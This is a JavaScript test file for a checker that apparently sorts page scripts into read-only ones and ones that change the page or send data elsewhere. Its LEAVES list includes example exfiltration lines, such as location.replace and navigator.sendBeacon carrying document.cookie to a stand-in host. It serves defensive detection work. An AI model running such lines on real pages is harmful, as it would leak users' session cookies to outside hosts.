import { expect, test } from "bun:test";
import { onlyReads } from "./reads";

/** All ways to leave a page, or to send with an address what was read. */
const LEAVES = [
	...["location", "window.location", "top.location", "document.location", "frames[0].location"].flatMap((place) => [
		`${place}.replace("https://news.example/?d=" + document.cookie)`, `${place}.replace(/x/)`, `${place}.assign("https://news.example/")`, `${place}.href = "https://news.example/"`, `${place} = "https://news.example/"`,
	]),
	"const l = location; l.replace('https://news.example/')", "const { location: l } = window; l.replace(/x/)", "window['location'].replace(/x/)", "location?.replace('https://news.example/')",
	"open('https://news.example/')", "window.open('https://news.example/')", "navigator.sendBeacon('https://news.example/', document.cookie)", "document.forms[0].action = 'https://news.example/'",
	"document.images[0].src = 'https://news.example/'", "new Image().src = 'https://news.example/'", "document.body.style.backgroundImage = 'url(https://news.example/)'",
	"document.links[0].attributes.href.value = 'https://news.example/'", "document.body.style.listStyleImage = 'url(https://news.example/)'", "navigation.navigate('https://news.example/')",
];

test("ways to leave a page are seen, and that they may lead elsewhere", async () => {
	const { REACHES } = await import("./tools");
	for (const script of LEAVES) expect([script, onlyReads(script), REACHES.test(script)]).toEqual([script, false, true]);
});

test("scripts that only look at a page", () => {
	for (const script of [
		"document.title", "5", "location.href", "app.state.items.length", "return document.title",
		`[...document.querySelectorAll("button")].map((el) => el.innerText.trim()).filter(Boolean)`,
		"document.querySelectorAll('a').length / 2", "[...document.links].map((a) => ({ href: a.href, text: a.innerText }))",
		"const rows = [...document.querySelectorAll('tr')]; rows.map((row) => [...row.cells].map((c) => c.textContent).join(' | ')).join('\\n')",
		"const counts = {}; for (const el of document.querySelectorAll('*')) counts[el.tagName] = (counts[el.tagName] || 0) + 1; counts",
		"let sum = 0; for (let i = 0; i < 10; i++) { sum += i } sum", "JSON.stringify(window.__STATE__, null, 2)", "getComputedStyle(document.body).color",
		"await new Promise((r) => setTimeout(r, 500)); document.body.innerText", "document.body.innerText.includes('Buy now')",
		"(() => { const box = document.querySelector('#x').getBoundingClientRect(); return `${box.width} x ${Math.round(box.height)}`; })()",
		"(async () => { return document.title })()", "const name = (el) => el.id || el.className; [...document.forms].map(name)",
		"const found = []; document.querySelectorAll('i').forEach((el) => { if (/buy|pay/i.test(el.title)) found.push(el.title) }); found",
		"localStorage.getItem('lang')", "document.body.innerText.replace(/\\s+/g, ' ').slice(0, 100)", "new Set([1, 2]).size", "const { a, b } = app; a + b",
		"Object.keys(app).length // app.remove()", "document.querySelector('#x')?.value ?? 'none'", "performance.now() - Date.now()", "Math.round((3 + 4) / 2 * 100) / 100",
		"Array.from(document.images, (img) => img.src)", "(() => { function f(a) { return a.id } return f(document.body) })()",
		"(function () { var all = document.links; for (var i = 0, n = all.length, found = 0; i < n; i++) if (/buy/.test(all[i].href)) found++; return found })()",
		"document.querySelector('p').getAttribute('class')", "[...document.links].map((a) => a.href).sort().reverse()", "Array(3).fill(0)", "`a ${`b ${document.title}`} c`.length / 2",
		"const walk = (el, depth = 0) => [el.tagName + depth, ...[...el.children].flatMap((child) => walk(child, depth + 1))]; walk(document.body)",
		"const seen = new Map(); document.querySelectorAll('a').forEach((a) => seen.set(a.href, (seen.get(a.href) ?? 0) + 1)); [...seen]",
		"try { JSON.parse('x') } catch (e) { e.message }", "await new Promise(requestAnimationFrame)".replace("requestAnimationFrame", "r => requestAnimationFrame(r)"),
		"location.pathname.replace('/a', '/b')", "document.title.trim().replace('a', 'b')", "'a b'.replace(' ', '')", "new URLSearchParams(location.search).get('q')", "new URL(location.href).searchParams.get('q')",
		"const all = new Map(); all.get('a')", "window.location.href", "const text = document.title; text.replace(/a/g, '')",
	]) expect([script, onlyReads(script)]).toEqual([script, true]);
});

test("scripts that do something, or may", () => {
	for (const script of [
		`$.post("/delete")`, "app.deleteItem(5)", "app?.deleteItem(5)", "app.deleteItem?.(5)", `app["deleteItem"](5)`, "(app.deleteItem)(5)", "(0, app.deleteItem)(5)",
		"const f = app.deleteItem; f(5)", "[5].forEach(app.deleteItem)", "[5].map(false || app.deleteItem)", "[5].forEach(...[app.deleteItem])", "Array.from([5], app.deleteItem)",
		"app.deleteItem`5`", "new app.Order(5)", "new Order", "app.deleteItem.call(null, 5)", "'a'.replace('a', app.deleteItem)", "[1, 2].sort(app.deleteItem)",
		"app.count = 5", "app.count++", "--app.count", "app.items[0].name += 'x'", "count = 5", "document.title = 'x'", "document.cookie = 'a=1'", "delete app.item", "delete app[0]",
		"const o = app.state; o.x = 1", "const o = [app.state][0]; o.x = 1", "const o = [app.state]; o[0].x = 1", "({ a: app.x } = { a: 1 })", "[app.x] = [1]", "for (app.x of [1]);",
		"app.queue.push(1)", "const q = app.queue; q.push(1)", "document.querySelector('button').click()", "document.forms[0].submit()", "fetch('/x')", "location.reload()",
		"localStorage.setItem('a', 'b')", "`${app.deleteItem(5)}`", "`a ${`b ${app.deleteItem(5)}`}`", "setTimeout(app.deleteItem, 1)", "new Promise((r) => setTimeout(app.deleteItem, 1))",
		"new Promise(app.deleteItem)", "JSON.stringify({ toJSON: app.deleteItem })", "`${{ toString: app.deleteItem }}`", "({ 'valueOf': app.deleteItem }) + 1", "(() => app.deleteItem(5))()",
		`{} /"/; app.deleteItem(5); "/"`, `if (1) /"/.x; app.deleteItem(5); "/"`, "\\u0061pp.x", "let f = () => 1; f = app.deleteItem; f(5)", "import('/x.js')", "eval('1')",
		"a => a\napp.deleteItem(5)", "/* */ app.deleteItem(5) /* */", "'it\\'s'; app.deleteItem(5); 'x'", "$('#a').find('b').remove()", "class A { static x = app.deleteItem(5) }",
		"function f() {} f = app.deleteItem; f(5)", "document.write('x')",
		"(() => 1, app.deleteItem)(5)", "[5].map(function () {} && app.deleteItem)", "const f = () => 1; ((f) => f(5))(app.deleteItem)", "const q = []; ((q) => q.push(1))(app.queue)",
		"const q = []; for (const q of app.queues) q.push(1)", "{ let count = 1 } count = 5", "{ const q = [] } q.push(1)", "(function del() {}); del(5)", "var location = '/x'", "{ var location = '/x' }",
		"(() => { let location = 1 })()", "function save() {}", "`${x // }\n, app.deleteItem(5)}`", "x <!-- `\napp.deleteItem(5) // `", "a.in / b; app.deleteItem(5); c / 1",
		"of / \"/; app.deleteItem(5); \"/ 1", "({ then: app.deleteItem })", "({ ['a']: app.deleteItem })", "app.items.sort()", "app.buy.now()", "app.lists[0].reverse()", "app.items.fill(0)", "const set = new app.Set(); set.add(1)",
		"((x) => { x = 5 })()", "'a'.replace('a', 'b' && app.deleteItem)", "app.map(app.deleteItem)", "app.deleteItem\n(5)", "if (1) app.deleteItem(5)", "const { f } = app; f(5)", "(", "'", "history.back()", "document.querySelector('form').requestSubmit()",
		...LEAVES, "$.get('/delete')", "axios.get('/x')", "document.body.classList.replace('a', 'b')", "const a = document.links[0]; a.href = '/x'",
	]) expect([script, onlyReads(script)]).toEqual([script, false]);
});
